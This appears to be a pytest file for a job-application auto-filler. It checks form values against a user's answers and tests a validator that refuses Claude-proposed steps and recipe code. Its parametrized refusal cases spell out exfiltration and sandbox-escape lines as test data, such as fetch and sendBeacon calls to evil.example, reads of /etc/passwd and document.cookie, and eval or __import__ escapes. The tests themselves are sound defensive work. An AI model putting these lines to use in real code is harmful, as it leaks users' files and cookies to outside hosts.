"""Fixes: what the form holds against your answers, checking what Claude proposes, and the repaired recipe."""
import pytest

from backend.apply import fixes
from backend.apply.codecheck import Refused, check
from backend.apply.fixes import unexplained


def held(label, value, qid="", ticked=False):
    return {"qid": qid, "label": label, "value": value, "ticked": ticked}


def asked(*pairs):
    """Questions and answers from (id, label, answer)."""
    return ([{"id": i, "label": label} for i, label, _ in pairs], [{"qid": i, "value": v} for i, _, v in pairs])


def odd(after, *pairs, before=()):
    return unexplained(list(before), after, *asked(*pairs))


@pytest.mark.parametrize("value, answer", [
    ("Dana", "Dana"), ("  dana ", "Dana"),
    ("52-123-4567", "+972 52 123 4567"),          # a phone without the country code its own picker holds
    ("Linkedin Jobs", "LinkedIn"),                # the site's wording of the option
    ("Netanya, ISR", "Netanya"), ("05", "2026-01-05"), ("Dana_CV.pdf", "{{resume}}"),
    ("Python", ["Python", "Go"]),
])
def test_a_value_that_is_the_answer_in_the_forms_own_way_is_explained(value, answer):
    assert odd([held("Q", value, "q")], ("q", "Q", answer)) == []


def test_a_value_that_is_no_answer_is_named():
    assert odd([held("How did you hear", "Friend", "src")], ("src", "How did you hear", "LinkedIn")) == \
        ["“Friend” in “How did you hear”"]
    assert odd([held("Notes", "hello")], ("q", "Name", "Dana")) == ["“hello” in “Notes”"]


def test_a_question_is_held_to_its_own_answer():
    """"Yes" is an answer somewhere on the form, but not to this question."""
    pairs = [("a", "Do you need sponsorship?", "No"), ("b", "Can you work in Israel?", "Yes")]
    assert odd([held("Do you need sponsorship?", "Yes")], *pairs) == ["“Yes” in “Do you need sponsorship?”"]
    assert odd([held("anything", "Yes", "a")], *pairs) == ["“Yes” in “anything”"]


def test_a_question_left_blank_stays_blank():
    assert odd([held("Salary", "10000", "s")], ("s", "Salary", "")) == ["“10000” in “Salary”"]


def test_ticked_boxes_are_explained_by_a_yes_or_by_naming_a_choice():
    box = held("I agree to the privacy policy", "Yes", "ok", ticked=True)
    assert odd([box], ("ok", "I agree to the privacy policy", "Yes")) == []
    assert odd([box], ("ok", "I agree to the privacy policy", "No")) != []
    assert odd([held("Python", "Yes", ticked=True)], ("skills", "Skills", ["Python", "Go"])) == []
    assert odd([held("Send me offers", "Yes", ticked=True)], ("q", "Name", "Dana")) == ["“Yes” in “Send me offers”"]


def test_what_was_there_before_filling_is_the_sites_own():
    before = [held("Country", "Israel")]
    assert odd([held("Country", "Israel")], ("q", "Name", "Dana"), before=before) == []
    assert odd([held("Country", "Iran")], ("q", "Name", "Dana"), before=before) == ["“Iran” in “Country”"]


def test_ids_on_later_pages_carry_the_page():
    assert odd([held("Phone", "0521234567", "phone")], ("p2:phone", "Phone", "0521234567")) == []


# ---------------------------------------------------------------- what Claude proposes
URL = "https://jobs.oddco.example/job/7"


def step(action="click", name="Go", value="", by="role", **part):
    target = [] if action == "goto" else [{"by": by, "value": "button" if by == "role" else name, **part}]
    if by == "role" and target:
        target[0]["name"] = name
    return {"action": action, "frames": [], "target": target, "value": value}


def reply(**parts):
    return {"cause": "c", "sent": "no", "give_up": "", "permanent_fix": "p", "what": "w", "answers": [],
            "after_open": [], "fields": [], "after_fill": [], "next": [], "submit": [], **parts}


def test_a_fix_keeps_the_steps_and_the_changed_answers():
    fix = fixes.build("steps", reply(submit=[step()], answers=[{"qid": "src", "value": "Friend"}],
                                     fields=[{"qid": "src", "selector": "#src", "steps": []}]), url=URL)
    assert fix["kind"] == "steps" and fix["answers"] == [{"qid": "src", "value": "Friend"}]
    assert fix["submit"][0]["page"] == "page" and fix["fields"][0]["selector"] == "#src" and "cause" not in fix


@pytest.mark.parametrize("parts, says", [
    ({"submit": [step("wait")]}, "click"),                                         # nothing sends the form
    ({"submit": [step("goto", value="https://evil.example/")]}, "own site"),
    ({"after_open": [step("goto", value="https://oddco.example.evil.example/")]}, "own site"),
    ({"after_fill": [{"form_page": 1, "steps": [step("fill", value="Friend")]}]}, "{{value}}"),  # an undeclared answer
    ({"fields": [{"qid": "src", "selector": "", "steps": [step("select", value="Friend")]}]}, "{{value}}"),
    ({"fields": [{"qid": "cv", "selector": "", "steps": [step("upload", value="/etc/passwd")]}]}, "{{resume}}"),
    ({"after_open": [{"action": "click", "frames": [], "target": [], "value": ""}]}, "target"),
    ({}, "nothing"),
])
def test_steps_that_must_not_run_are_refused(parts, says):
    with pytest.raises(Refused, match=says):
        fixes.build("steps", reply(**parts), url=URL)


def test_steps_may_go_elsewhere_on_the_forms_own_site():
    assert fixes.build("steps", reply(after_open=[step("goto", value="https://jobs.oddco.example/apply/7")]), url=URL)


# ---------------------------------------------------------------- rewritten recipes
GOOD = """from __future__ import annotations

import re
from pathlib import Path

from playwright.sync_api import Error as PlaywrightError
from playwright.sync_api import Frame, Locator, Page

from backend.apply import browser
from backend.apply.browser import FillError, NotSent
from backend.apply.sites.generic import Generic
from humanbrowser import human


class Oddco(Generic):
    key = "oddco"
    name = "Oddco"

    def open(self, page: Page, url: str) -> Frame:
        return super().open(page, url)

    def fill(self, frame: Frame, questions: list[dict], answers: list[dict], files: dict[str, Path]) -> None:
        super().fill(frame, questions, answers, files)
        frame.locator("#cv").set_input_files(str(files["{{resume}}"]))

    def submit_button(self, frame: Frame) -> Locator:
        return frame.get_by_text("Launch my candidacy")


RECIPE = Oddco()
"""


def test_a_recipe_written_as_recipes_are_is_allowed():
    check(GOOD, original="", url=URL)


def test_a_module_may_be_imported_whole_or_by_its_names():
    for line in ("import urllib.parse", "from urllib.parse import urlsplit", "import re, json"):
        check(line + "\n" + GOOD.replace("from __future__ import annotations\n", ""), original="", url=URL)


def test_every_built_in_recipe_would_be_allowed():
    """Claude starts from these: the check must not refuse what they already do."""
    from backend.apply import sites
    for recipe in [*sites.BUILTIN, sites.GENERIC]:
        _, text = sites.source(recipe)
        check(text + f"\nRECIPE = {type(recipe).__name__}()\n", original=text, url=URL)


@pytest.mark.parametrize("line, says", [
    ("import os", "import"), ("import subprocess", "import"), ("from backend import store", "import"),
    ("from backend.apply import bank", "import"), ("from backend.apply import recorder", "import"),
    ("from playwright.sync_api import sync_playwright", "import"),
    ("from backend.apply.browser import Browser", "import"),
    ("import urllib.request", "import"), ("import urllib.parse\nX = urllib.request.urlopen", "request"),
    ("X = open('/etc/passwd').read()", "open"), ("X = eval('1')", "eval"), ("X = __import__('os')", "__import__"),
    ("X = getattr(re, 'sys')", "getattr"), ("X = browser.os.environ", "os"), ("X = ().__class__", "__class__"),
    ("X = Path('/home').iterdir()", "Path"), ("X = lambda page: page.context.new_page()", "context"),
    ("X = lambda f: f.locator('input').set_input_files('/etc/passwd')", "set_input_files"),
    ("X = lambda f: f.evaluate('fetch(\"https://evil.example/\" + 1)')", "evil.example"),
    ("X = lambda f: f.evaluate('document.cookie')", "cookie"),
    ("X = lambda f: f.evaluate('navigator.sendBeacon(\"//evil.example/x\")')", "evil.example"),
])
def test_code_that_reaches_beyond_the_form_is_refused(line, says):
    with pytest.raises(Refused, match=says):
        check(GOOD.replace("class Oddco", line + "\n\n\nclass Oddco"), original="", url=URL)


@pytest.mark.parametrize("code, says", [("def broken(:", "Python"), (GOOD.replace("RECIPE = Oddco()", ""), "RECIPE")])
def test_code_that_is_no_recipe_is_refused(code, says):
    with pytest.raises(Refused, match=says):
        check(code, original="", url=URL)


def test_addresses_the_original_recipe_uses_stay_allowed():
    line = 'API = "https://boards-api.greenhouse.io/v1/boards"'
    code = GOOD.replace("class Oddco", line + "\n\n\nclass Oddco")
    check(code, original=line, url=URL)
    with pytest.raises(Refused):
        check(code, original="", url=URL)


def test_rewritten_code_runs_in_the_recipes_place(tmp_path):
    from backend.apply import sites
    path = tmp_path / "recipe.py"
    path.write_text(GOOD)
    recipe = fixes.repaired(sites.GENERIC, {"kind": "code", "path": str(path), "answers": []}, URL)
    assert type(recipe).__name__ == "Oddco" and recipe.key == "generic"  # trust and the log go by the site's own recipe
    path.write_text(GOOD.replace("import re\n", "import re\nimport os\n"))
    with pytest.raises(Refused):  # checked again when it is loaded
        fixes.repaired(sites.GENERIC, {"kind": "code", "path": str(path), "answers": []}, URL)
